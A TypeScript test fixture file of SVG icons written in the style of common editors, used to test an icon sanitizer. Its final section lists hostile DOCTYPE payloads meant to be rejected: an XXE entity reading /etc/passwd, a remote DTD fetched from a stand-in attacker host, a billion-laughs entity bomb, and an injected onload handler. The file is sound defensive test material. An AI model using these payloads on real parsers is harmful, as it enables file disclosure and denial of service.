/**
 * Hand-written icons in the form that common SVG editors save them, for the
 * unit and real-browser regressions of the icon sanitizer. No editor wrote
 * any of them.
 *
 * Each one keeps what makes editor output differ from a bare `<svg>` snippet:
 * an XML declaration, generator comments, the SVG 1.0 and 1.1 DOCTYPEs (also
 * single-quoted and over two lines), editor namespaces and RDF metadata,
 * `<title>` and `<desc>`, a byte order mark with CRLF line endings, and
 * embedded raster images whose base64 is wrapped over several lines,
 * Illustrator's internal CSS, Inkscape clones and path effects, and
 * `<symbol>`/`<use>` sprites. The
 * artwork itself is small and deterministic, so a spec can assert that it
 * survived by comparing one attribute with a literal.
 */

/** A 1×1 PNG, as it must be stored once the line breaks are removed. */
export const EMBEDDED_PNG_BASE64 =
    "iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAQAAAC1HAwCAAAAC0lEQVR42mNk+A8AAQUBAScY42YAAAAASUVORK5CYII=";

/** The same PNG wrapped at 76 characters, the MIME line length. */
const WRAPPED_PNG_BASE64 =
    "iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAQAAAC1HAwCAAAAC0lEQVR42mNk+A8AAQUB\n" +
    "AScY42YAAAAASUVORK5CYII=\n";

export const SVG_1_1_DOCTYPE =
    '<!DOCTYPE svg PUBLIC "-//W3C//DTD SVG 1.1//EN" "http://www.w3.org/Graphics/SVG/1.1/DTD/svg11.dtd">';

export interface EditorIcon {
    editor: string;
    svg: string;
    /** A CSS selector and attribute whose value proves the artwork survived. */
    artwork: { selector: string; attribute: string; value: string };
    /** Present when the icon embeds a raster image that must be kept. */
    embeddedImage?: string;
}

export const INKSCAPE_ICON: EditorIcon = {
    editor: "Inkscape",
    svg: `<?xml version="1.0" encoding="UTF-8" standalone="no"?>
<!-- Created with Inkscape (http://www.inkscape.org/) -->

<svg
   width="24"
   height="24"
   viewBox="0 0 24 24"
   version="1.1"
   id="svg5"
   inkscape:version="1.3 (0e150ed6c4, 2023-07-21)"
   sodipodi:docname="person.svg"
   xmlns:inkscape="http://www.inkscape.org/namespaces/inkscape"
   xmlns:sodipodi="http://sodipodi.sourceforge.net/DTD/sodipodi-0.dtd"
   xmlns:xlink="http://www.w3.org/1999/xlink"
   xmlns="http://www.w3.org/2000/svg"
   xmlns:svg="http://www.w3.org/2000/svg">
  <sodipodi:namedview
     id="namedview7"
     pagecolor="#ffffff"
     bordercolor="#000000"
     inkscape:document-units="px" />
  <defs
     id="defs2" />
  <g
     inkscape:label="Layer 1"
     inkscape:groupmode="layer"
     id="layer1">
    <path
       style="fill:#1a1a1a;stroke:none;stroke-width:0.264583"
       d="M 12,2 A 4,4 0 1 0 12,10 A 4,4 0 1 0 12,2 Z M 4,22 C 4,16 8,13 12,13 C 16,13 20,16 20,22 Z"
       id="path1" />
    <image
       width="4"
       height="4"
       preserveAspectRatio="none"
       xlink:href="data:image/png;base64,${WRAPPED_PNG_BASE64}"
       id="image1"
       x="18"
       y="2" />
  </g>
</svg>
`,
    artwork: {
        selector: "path",
        attribute: "d",
        value: "M 12,2 A 4,4 0 1 0 12,10 A 4,4 0 1 0 12,2 Z M 4,22 C 4,16 8,13 12,13 C 16,13 20,16 20,22 Z",
    },
    embeddedImage: `data:image/png;base64,${EMBEDDED_PNG_BASE64}`,
};

export const ILLUSTRATOR_ICON: EditorIcon = {
    editor: "Illustrator",
    svg: `<?xml version="1.0" encoding="utf-8"?>
<!-- Generator: Adobe Illustrator 16.0.0, SVG Export Plug-In . SVG Version: 6.00 Build 0)  -->
${SVG_1_1_DOCTYPE}
<svg version="1.1" id="Layer_1" xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink" x="0px" y="0px"
\t width="24px" height="24px" viewBox="0 0 24 24" enable-background="new 0 0 24 24" xml:space="preserve">
<g>
\t<rect x="3" y="5" fill="#1D1D1B" width="18" height="14"/>
\t<polygon fill="#FFFFFF" points="5,7 12,12 19,7 "/>
</g>
<image overflow="visible" width="1" height="1" transform="matrix(4 0 0 4 18 2)" xlink:href="data:image/png;base64,${WRAPPED_PNG_BASE64}">
</image>
</svg>
`,
    artwork: {
        selector: "polygon",
        attribute: "points",
        // Illustrator's trailing space is not geometry; DOMPurify trims it.
        value: "5,7 12,12 19,7",
    },
    embeddedImage: `data:image/png;base64,${EMBEDDED_PNG_BASE64}`,
};

export const DRAWIO_ICON: EditorIcon = {
    editor: "draw.io",
    svg: `<?xml version="1.0" encoding="UTF-8"?>
${SVG_1_1_DOCTYPE}
<svg xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink" version="1.1" width="41px" height="71px" viewBox="-0.5 -0.5 41 71" content="&lt;mxfile host=&quot;app.diagrams.net&quot;&gt;&lt;diagram id=&quot;actor&quot; name=&quot;Page-1&quot;&gt;&lt;/diagram&gt;&lt;/mxfile&gt;"><defs/><g><ellipse cx="20" cy="8" rx="7.5" ry="7.5" fill="rgb(255, 255, 255)" stroke="rgb(0, 0, 0)" pointer-events="all"/><path d="M 20 15.5 L 20 40.5 M 20 20.5 L 5 20.5 M 20 20.5 L 35 20.5 M 20 40.5 L 5 55.5 M 20 40.5 L 35 55.5" fill="none" stroke="rgb(0, 0, 0)" stroke-miterlimit="10" pointer-events="all"/></g><g><g transform="translate(-0.5 -0.5)"><switch><foreignObject pointer-events="none" width="100%" height="100%" requiredFeatures="http://www.w3.org/TR/SVG11/feature#Extensibility" style="overflow: visible; text-align: left;"><div xmlns="http://www.w3.org/1999/xhtml">Actor</div></foreignObject><text x="20" y="69" fill="rgb(0, 0, 0)" font-family="Helvetica" font-size="12px" text-anchor="middle">Actor</text></switch></g></g></svg>`,
    artwork: {
        selector: "path",
        attribute: "d",
        value: "M 20 15.5 L 20 40.5 M 20 20.5 L 5 20.5 M 20 20.5 L 35 20.5 M 20 40.5 L 5 55.5 M 20 40.5 L 35 55.5",
    },
};

export const INKSCAPE_0_92_ICON: EditorIcon = {
    editor: "Inkscape 0.92",
    svg: `<?xml version="1.0" encoding="UTF-8" standalone="no"?>
<!-- Created with Inkscape (http://www.inkscape.org/) -->

<svg
   xmlns:dc="http://purl.org/dc/elements/1.1/"
   xmlns:cc="http://creativecommons.org/ns#"
   xmlns:rdf="http://www.w3.org/1999/02/22-rdf-syntax-ns#"
   xmlns:svg="http://www.w3.org/2000/svg"
   xmlns="http://www.w3.org/2000/svg"
   xmlns:xlink="http://www.w3.org/1999/xlink"
   xmlns:sodipodi="http://sodipodi.sourceforge.net/DTD/sodipodi-0.dtd"
   xmlns:inkscape="http://www.inkscape.org/namespaces/inkscape"
   width="24"
   height="24"
   viewBox="0 0 24 24"
   version="1.1"
   id="svg8"
   inkscape:version="0.92.4 (5da689c313, 2019-01-14)"
   sodipodi:docname="folder.svg">
  <defs
     id="defs2" />
  <sodipodi:namedview
     id="base"
     pagecolor="#ffffff"
     inkscape:zoom="22.4"
     inkscape:current-layer="layer1" />
  <metadata
     id="metadata5">
    <rdf:RDF>
      <cc:Work
         rdf:about="">
        <dc:format>image/svg+xml</dc:format>
        <dc:type
           rdf:resource="http://purl.org/dc/dcmitype/StillImage" />
        <dc:title></dc:title>
      </cc:Work>
    </rdf:RDF>
  </metadata>
  <g
     inkscape:label="Layer 1"
     inkscape:groupmode="layer"
     id="layer1">
    <path
       style="fill:#e6b800;fill-opacity:1;stroke:#000000;stroke-width:0.5"
       d="M 2,5 H 9 L 11,7 H 22 V 20 H 2 Z"
       id="path10"
       inkscape:connector-curvature="0" />
    <image
       y="2"
       x="18"
       id="image12"
       xlink:href="data:image/png;base64,${WRAPPED_PNG_BASE64}"
       preserveAspectRatio="none"
       height="4"
       width="4" />
  </g>
</svg>
`,
    artwork: {
        selector: "path",
        attribute: "d",
        value: "M 2,5 H 9 L 11,7 H 22 V 20 H 2 Z",
    },
    embeddedImage: `data:image/png;base64,${EMBEDDED_PNG_BASE64}`,
};

export const SKETCH_ICON: EditorIcon = {
    editor: "Sketch",
    svg: `<?xml version="1.0" encoding="UTF-8"?>
<svg width="24px" height="24px" viewBox="0 0 24 24" version="1.1" xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink">
    <!-- Generator: Sketch 52.6 (67491) - http://www.bohemiancoding.com/sketch -->
    <title>clipboard</title>
    <desc>Created with Sketch.</desc>
    <g id="Page-1" stroke="none" stroke-width="1" fill="none" fill-rule="evenodd">
        <g id="clipboard" fill="#000000" fill-rule="nonzero">
            <polygon id="Path" points="6 3 18 3 18 21 6 21"></polygon>
        </g>
    </g>
</svg>`,
    artwork: {
        selector: "polygon",
        attribute: "points",
        value: "6 3 18 3 18 21 6 21",
    },
};

/** Batik writes the SVG 1.0 DOCTYPE over two lines with single quotes. */
export const BATIK_ICON: EditorIcon = {
    editor: "Batik",
    svg: `<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE svg PUBLIC '-//W3C//DTD SVG 1.0//EN'
          'http://www.w3.org/TR/2001/REC-SVG-20010904/DTD/svg10.dtd'>
<svg xmlns:xlink="http://www.w3.org/1999/xlink" style="fill-opacity:1; color-rendering:auto; color-interpolation:auto; text-rendering:auto; stroke:black; stroke-linecap:square; stroke-miterlimit:10; shape-rendering:auto; stroke-opacity:1; fill:black; stroke-dasharray:none; font-weight:normal; stroke-width:1; font-family:'Dialog'; font-style:normal; stroke-linejoin:miter; font-size:12px; stroke-dashoffset:0; image-rendering:auto;" width="24" height="24" xmlns="http://www.w3.org/2000/svg"
><!--Generated by the Batik Graphics2D SVG Generator--><defs id="genericDefs"
  /><g
  ><g
    ><rect x="4" width="16" height="16" y="4" style="stroke:none;"
    /></g
  ></g
></svg
>
`,
    artwork: { selector: "rect", attribute: "width", value: "16" },
};

/**
 * Illustrator's "Internal CSS" styling option: colours live in a `<style>`
 * element and reach the shapes through classes. The sanitizer removes the
 * stylesheet, so the shapes keep their geometry but lose these colours.
 */
export const ILLUSTRATOR_INTERNAL_CSS_ICON: EditorIcon = {
    editor: "Illustrator with internal CSS",
    svg: `<?xml version="1.0" encoding="utf-8"?>
<!-- Generator: Adobe Illustrator 27.0.0, SVG Export Plug-In . SVG Version: 6.00 Build 0)  -->
<svg version="1.1" id="Ebene_1" xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink" x="0px" y="0px"
\t viewBox="0 0 24 24" style="enable-background:new 0 0 24 24;" xml:space="preserve">
<style type="text/css">
\t.st0{fill:#1D1D1B;}
\t.st1{fill:#FFFFFF;}
</style>
<g>
\t<rect x="3" y="5" class="st0" width="18" height="14"/>
\t<polygon class="st1" points="5,7 12,12 19,7 "/>
</g>
</svg>
`,
    artwork: { selector: "rect", attribute: "width", value: "18" },
};

/**
 * Inkscape artwork that leans on its own namespaces: a clone (`<use>` with
 * `xlink:href`), an arc that Inkscape describes in `sodipodi:` attributes,
 * a path effect in `<defs>`, guides and a grid in the named view, and text
 * with `xml:space`.
 */
export const INKSCAPE_CLONE_ICON: EditorIcon = {
    editor: "Inkscape with clones and path effects",
    svg: `<?xml version="1.0" encoding="UTF-8" standalone="no"?>
<svg
   width="24"
   height="24"
   viewBox="0 0 24 24"
   version="1.1"
   id="svg1"
   inkscape:version="1.3.2 (091e20e, 2023-11-25)"
   xmlns:inkscape="http://www.inkscape.org/namespaces/inkscape"
   xmlns:sodipodi="http://sodipodi.sourceforge.net/DTD/sodipodi-0.dtd"
   xmlns:xlink="http://www.w3.org/1999/xlink"
   xmlns="http://www.w3.org/2000/svg"
   xmlns:svg="http://www.w3.org/2000/svg">
  <sodipodi:namedview
     id="namedview1"
     showgrid="true">
    <inkscape:grid
       id="grid1"
       units="px"
       spacingx="1"
       spacingy="1" />
    <sodipodi:guide
       position="12,12"
       orientation="0,-1"
       id="guide1" />
  </sodipodi:namedview>
  <defs
     id="defs1">
    <inkscape:path-effect
       effect="bspline"
       id="path-effect1"
       is_visible="true" />
  </defs>
  <g
     inkscape:label="Layer 1"
     inkscape:groupmode="layer"
     id="layer1">
    <path
       sodipodi:type="arc"
       style="fill:#1a1a1a"
       id="arc1"
       sodipodi:cx="6"
       sodipodi:cy="6"
       sodipodi:rx="4"
       sodipodi:ry="4"
       d="M 10,6 A 4,4 0 0 1 6,10 4,4 0 0 1 2,6 4,4 0 0 1 6,2 4,4 0 0 1 10,6 Z"
       inkscape:path-effect="#path-effect1"
       inkscape:original-d="M 10,6 A 4,4 0 0 1 6,10" />
    <use
       x="0"
       y="0"
       xlink:href="#arc1"
       id="clone1"
       transform="translate(12,12)"
       inkscape:transform-center-x="1" />
    <text
       xml:space="preserve"
       style="font-size:4px;font-family:sans-serif"
       x="2"
       y="22"
       id="text1"
       inkscape:label="caption"><tspan
         sodipodi:role="line"
         id="tspan1"
         x="2"
         y="22">Egon</tspan></text>
  </g>
</svg>
`,
    artwork: {
        selector: "use",
        attribute: "transform",
        value: "translate(12,12)",
    },
};

/**
 * An icon drawn from a sprite: the artwork sits in `<symbol>` elements and
 * `<use>` draws it, once by `href` and once by the older `xlink:href`.
 */
export const SPRITE_ICON: EditorIcon = {
    editor: "symbol and use sprite",
    svg: `<svg xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink" viewBox="0 0 24 24">
  <defs>
    <symbol id="icon-person" viewBox="0 0 24 24"><path d="M4 22c0-6 4-9 8-9s8 3 8 9z"/></symbol>
    <symbol id="icon-badge" viewBox="0 0 8 8"><circle cx="4" cy="4" r="4"/></symbol>
  </defs>
  <use href="#icon-person" width="24" height="24"/>
  <use xlink:href="#icon-badge" x="16" y="0" width="8" height="8"/>
</svg>`,
    artwork: {
        selector: "symbol path",
        attribute: "d",
        value: "M4 22c0-6 4-9 8-9s8 3 8 9z",
    },
};

/**
 * An icon as a Windows text tool leaves it: a UTF-8 byte order mark first and
 * CRLF line endings throughout, inside the wrapped base64 as well.
 */
function withByteOrderMarkAndCrlf(icon: EditorIcon): EditorIcon {
    return {
        ...icon,
        editor: `${icon.editor} with BOM and CRLF`,
        svg: `\uFEFF${icon.svg.replace(/\n/g, "\r\n")}`,
    };
}

export const EDITOR_ICONS: readonly EditorIcon[] = [
    INKSCAPE_ICON,
    INKSCAPE_0_92_ICON,
    ILLUSTRATOR_ICON,
    withByteOrderMarkAndCrlf(ILLUSTRATOR_ICON),
    ILLUSTRATOR_INTERNAL_CSS_ICON,
    INKSCAPE_CLONE_ICON,
    DRAWIO_ICON,
    SKETCH_ICON,
    BATIK_ICON,
    SPRITE_ICON,
];

const HOSTILE_ARTWORK = '<path d="M2 2h20v20H2z"/>';

/**
 * DOCTYPEs that must keep an icon out, each around drawable artwork so that
 * only the declaration can be the reason it is rejected.
 */
export const HOSTILE_DOCTYPE_ICONS: readonly { attack: string; svg: string }[] =
    (
        [
            {
                attack: "an external entity (XXE)",
                prolog: '<!DOCTYPE svg [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>',
                body: "<text>&xxe;</text>",
            },
            {
                attack: "an external parameter entity",
                prolog: '<!DOCTYPE svg [<!ENTITY % remote SYSTEM "https://attacker.test/evil.dtd"> %remote;]>',
                body: "",
            },
            {
                attack: "nested entity expansion (billion laughs)",
                prolog:
                    '<!DOCTYPE svg [<!ENTITY lol "lol">' +
                    '<!ENTITY lol1 "&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;">' +
                    '<!ENTITY lol2 "&lol1;&lol1;&lol1;&lol1;&lol1;&lol1;&lol1;&lol1;&lol1;&lol1;">' +
                    '<!ENTITY lol3 "&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;">]>',
                body: "<text>&lol3;</text>",
            },
            {
                attack: "an injected default attribute",
                prolog: '<!DOCTYPE svg [<!ATTLIST svg onload CDATA "window.__egonExecuted=true">]>',
                body: "",
            },
            {
                attack: "entity declarations after the SVG 1.1 identifiers",
                prolog: `${SVG_1_1_DOCTYPE.slice(0, -1)} [<!ENTITY ns_extend "http://ns.adobe.com/Extensibility/1.0/">]>`,
                body: "",
            },
            {
                attack: "a lowercase keyword and an empty internal subset",
                prolog: "<!doctype svg [ ]>",
                body: "",
            },
            {
                attack: "a second DOCTYPE behind an accepted one",
                prolog: `${SVG_1_1_DOCTYPE}<!DOCTYPE svg [<!ENTITY a "b">]>`,
                body: "",
            },
            {
                attack: "a DOCTYPE for another root",
                prolog: '<!DOCTYPE html PUBLIC "-//W3C//DTD XHTML 1.0 Strict//EN" "http://www.w3.org/TR/xhtml1/DTD/xhtml1-strict.dtd">',
                body: "",
            },
        ] as const
    ).map(({ attack, prolog, body }) => ({
        attack,
        svg: `<?xml version="1.0"?>${prolog}<svg xmlns="http://www.w3.org/2000/svg">${body}${HOSTILE_ARTWORK}</svg>`,
    }));
